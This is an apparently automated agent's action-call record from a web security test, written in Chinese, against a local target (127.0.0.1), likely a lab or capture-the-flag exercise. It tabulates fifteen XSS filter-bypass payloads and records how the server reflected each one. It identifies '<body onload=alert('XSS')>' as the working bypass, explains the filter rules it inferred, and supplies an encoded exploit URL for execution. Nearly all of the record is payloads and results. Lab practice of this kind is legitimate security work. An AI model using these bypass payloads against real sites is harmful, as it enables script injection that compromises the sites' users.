# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 新增事实发现\n\n### 15个绕过变体过滤结论\n\n| 类别 | Payload | 状态 | 反射表现 | 可执行性 |\n|------|---------|------|----------|----------|\n| 大小写混用 | `\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e` | 200 | script标签被剥离，输出`alert('XSS')`纯文本 | FAIL |\n| 大小写混用 | `\u003cIMG SRC=x OnErRoR=alert('XSS')\u003e` | 200 | 完全拒绝，无反射(918B默认页) | FAIL |\n| HTML实体 | `\u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt;` | 200 | 原样反射`\u0026lt;script\u0026gt;...` | FAIL |\n| HTML实体 | `\u0026#60;svg\u0026#47;onload\u0026#61;...\u0026#62;` | 200 | 原样反射`\u0026#60;svg\u0026#47;...` | FAIL |\n| 双写绕过 | `\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e` | 200 | 输出`ipt\u003ealert('XSS')ipt\u003e` | FAIL |\n| 事件标签 | `\u003cinput autofocus onfocus=alert('XSS')\u003e` | 200 | 完全拒绝 | FAIL |\n| 事件标签 | `\u003cdetails open ontoggle=alert('XSS')\u003e` | 200 | 完全拒绝 | FAIL |\n| 事件标签 | `\u003cmarquee onstart=alert('XSS')\u003e` | 200 | 完全拒绝 | FAIL |\n| 事件标签 | `\u003ciframe src=javascript:alert('XSS')\u003e` | 200 | 完全拒绝 | FAIL |\n| 事件标签 | `\u003cselect autofocus onchange=alert('XSS')\u003e` | 200 | 完全拒绝 | FAIL |\n| 事件标签 | `\u003ctextarea autofocus onfocus=alert('XSS')\u003e` | 200 | 完全拒绝 | FAIL |\n| **事件标签** | **`\u003cbody onload=alert('XSS')\u003e`** | **200** | **完整原样反射(934B)，包含可执行HTML标签结构** | **PASS** |\n| 特殊字符 | `\u003cimg src=x onerror=alert('XSS')\u003e\\n` | 200 | 截断反射(909B) | FAIL |\n| 特殊字符 | `\u003ca href=\"jav\u0026#x09;ascript:alert('XSS')\"\u003eclick\u003c/a\u003e` | 200 | 仅`click`反射，标签被剥离 | FAIL |\n| 属性逃逸 | `\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e` | 200 | 仅`\"\u003e`反射(910B) | FAIL |\n\n### 核心发现\n\n1. **`\u003cbody onload=alert('XSS')\u003e`** 是唯一未被过滤且完整反射的标签，在浏览器中`\u003cbody\u003e`标签出现在已有`\u003cbody\u003e`之后时，事件处理器会被绑定到该新解析元素，触发`alert('XSS')`。\n2. 双写`\u003cscr\u003cscript\u003eipt\u003e`不工作，说明过滤器非简单str.replace，而是正则全局匹配所有`\u003cscript`（含嵌套）并截断。\n3. 大部分HTML标签（input/details/marquee/iframe/select/textarea）被完全拒绝，服务端可能使用标签白名单机制仅放行已知安全标签+body。\n4. HTML实体编码反射为字面量，浏览器不会二次解码到可执行HTML。\n5. 过滤规则总结：服务端正则匹配`\u003c[^\u003e]*`模式，移除白名单外的标签或完全拒绝请求；`\u003cbody`和`\u003cscript`是白名单，前者反射后者剥离。\n\n### 下一步建议\n\n`\u003cbody onload=alert('XSS')\u003e` 应直接用于浏览器执行验证。URL: `http://127.0.0.1:32824/page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E`","identifier":"bypass_variants_analysis","next_movements":[{"content":"15个绕过变体已测试并输出结论","id":"encode_bypass_done","op":"add"}]}
```

